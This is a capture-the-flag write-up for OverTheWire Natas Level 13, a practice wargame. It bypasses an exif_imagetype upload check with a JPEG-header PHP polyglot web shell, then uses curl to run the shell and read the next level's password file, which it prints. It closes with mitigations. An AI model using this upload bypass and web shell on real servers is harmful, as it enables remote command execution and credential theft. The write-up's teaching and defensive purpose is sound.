# OverTheWire Natas — Level 13

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / file upload with content-type check bypass (polyglot)
**Difficulty:** Intermediate
**Solved:** 9 December 2026
**Connection:** `http://natas13.natas.labs.overthewire.org/` (password from Level 12)

## Objective

Find the password for natas14. Same upload as Level 12, but now "we only accept image files!" — the server checks `exif_imagetype()` on the uploaded file.

## Solution

1. Log in as `natas13` (password from Level 12). The source shows the added check:
   ```php
   } else if (! exif_imagetype($_FILES['uploadedfile']['tmp_name'])) {
       echo "File is not an image";
   }
   ```
   The extension still comes from the `filename` POST field, as in Level 12.
2. `exif_imagetype()` only reads the first bytes of the file (the magic bytes). A file that starts with JPEG magic bytes `\xff\xd8\xff\xe0` passes the check even though the rest is PHP — a polyglot:
   ```
   printf '\xff\xd8\xff\xe0<?php passthru($_GET["cmd"]); ?>' > /tmp/natas/shell13.php
   curl -u natas13:<password> -F "MAX_FILE_SIZE=1000" -F "filename=shell.php" \
        -F "uploadedfile=@/tmp/natas/shell13.php" http://natas13.natas.labs.overthewire.org/index.php
   ```
   Response: `The file <a href="upload/644albpbwg.php">upload/644albpbwg.php</a> has been uploaded`
3. Use the shell to read the next password. The response begins with the JPEG magic bytes, so extract just the 32-character password:
   ```
   curl -u natas13:<password> "http://natas13.natas.labs.overthewire.org/upload/644albpbwg.php?cmd=cat%20/etc/natas_webpass/natas14" | grep -oE "[A-Za-z0-9]{32}"
   ```
   Output: `A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8`

## Result

Password for natas14: `A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8` — verified by logging in as natas14 (HTTP 200). (A first attempt took the whole first line including the magic bytes, which failed login with 401 — extracting the 32-character token fixed it.)

## Practical Explanation

- **Magic-byte checks only inspect the header:** `exif_imagetype()` confirms the file *starts* like an image; it says nothing about the rest of the file. PHP code after the header still executes when the file is requested as `.php`.
- **Polyglot files satisfy two parsers at once:** the same bytes are a "JPEG" to the image check and a PHP script to the web server.

## Lessons Learned

- Content checks that read only the first bytes can be bypassed by prepending the expected magic bytes.
- When shell output has binary garbage, extract the token with a pattern (`grep -oE "[A-Za-z0-9]{32}"`) instead of taking the whole line.

## Mitigation

- Re-encode uploaded images with a real image library instead of trusting magic bytes.
- Store uploads outside the web root with script execution disabled, and serve them with a safe content type.
